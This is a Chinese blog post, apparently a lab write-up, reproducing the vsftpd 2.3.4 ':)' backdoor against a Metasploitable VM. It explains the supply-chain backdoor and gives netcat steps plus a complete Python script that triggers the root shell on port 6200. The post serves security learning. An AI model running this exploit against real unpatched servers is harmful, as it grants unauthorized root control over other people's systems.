---
title: "微笑漏洞复现"
date: 2026-12-04
categories: ["实验记录"]
tags: ["漏洞复现", "vsftpd", "供应链投毒", "Metasploitable"]
slug: "smile-backdoor"
description: "vsftpd 2.3.4 笑脸后门（:）的原理分析与完整复现过程"
---

## 漏洞原理

### 前置知识

vsftpd是linux上用来跑FTP服务的软件，作用是提供文件上传下载，但是当时他的官方下载被篡改，植入了一段后门代码（供应链投毒），特征： 用户名带上 `:)` 就触发，所以大家叫它笑脸漏洞。

也就是扫描收到的用户名字符串，如果出现这个，就会跑后门函数， 目标机器自动开启 6200 端口，这个端口上放着无验证的系统 shell，而vsftpd 一般以 root 权限运行，后门开出来的 shell 自然也是 root 权限。 任何人连上 6200 就直接拿到最高 root 权限，可以删文件、读数据、装木马、控制这台服务器。

## 复现详细过程

1. 打开kali 和metaspoitable
2. 在靶机上面ifconfig，记一下他的ip
3. 拿到Ip之后要在kali上面利用nmap先确定版本看看是否能利用该漏洞

   ![](/img/smile-backdoor/image1.png)

   得到是 vsftpd 2.3.4,故可以利用该漏洞

4. 利用瑞士小军刀（netcat），连接靶机的21端口，输入user带有：），pass随便输入，注意：这里需要手动输入，此时靶机的6200端口开启，完成后请勿关闭此终端，保持下图的这个状态，不然6200端口也会随之关闭

   ![](/img/smile-backdoor/image2.png)

   账号需要有:)

5. kali另起一个终端，用nc连接6200端口，成功以root身份登入，漏洞复现完毕

   ![](/img/smile-backdoor/image3.png)

## Python 实现

具体代码

```python
import socket
import time

target_ip = "192.168.85.137"
ftp_port = 21

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((target_ip, ftp_port))

# 接收 FTP 欢迎横幅
banner = s.recv(1024)
print("[+] Banner:", banner.decode())

# 发送带 :) 的用户名，英文半角
s.send(b"USER test:)\r\n")
resp = s.recv(1024)
print("[+] USER resp:", resp.decode())

# 随便发一条 PASS，触发后门分支
s.send(b"PASS 123456\r\n")
resp = s.recv(1024)
print("[+] PASS resp:", resp.decode())

print("[*] 保持连接，现在新开终端执行：nc 192.168.85.137 6200")
try:
    while True:
        time.sleep(1)
except KeyboardInterrupt:
    s.close()
    print("\n[-] 连接关闭")
```

![](/img/smile-backdoor/image4.png)

![](/img/smile-backdoor/image5.png)
